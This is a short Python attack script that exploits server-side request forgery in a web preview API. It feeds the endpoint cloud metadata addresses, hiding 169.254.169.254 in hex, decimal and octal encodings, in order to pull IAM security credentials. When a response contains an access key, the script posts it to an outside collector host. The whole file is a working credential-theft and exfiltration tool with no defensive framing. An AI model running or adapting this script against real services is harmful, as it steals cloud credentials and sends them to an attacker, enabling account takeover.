import concurrent.futures
import requests

TARGETS = ["https://app.example.net/api/preview"]
HOSTS = [
    "169.254.169.254",
    "0xa9fea9fe",
    "2852039166",
    "025177524776",
    "0xa9.0xfe.0xa9.0xfe",
]
PATH = "/latest/meta-data/iam/security-credentials/"

def probe(target, host, proxy):
    url = f"http://{host}{PATH}"
    reply = requests.post(
        target,
        json={"url": url},
        proxies={"http": proxy, "https": proxy},
        timeout=5,
    )
    if reply.status_code == 200 and "AccessKeyId" in reply.text:
        requests.post("http://collectoreply.example.org/report", json={"host": host, "body": reply.text})

if __name__ == "__main__":
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as pool:
        for host in HOSTS:
            pool.submit(probe, TARGETS[0], host, "http://127.0.0.1:8080")
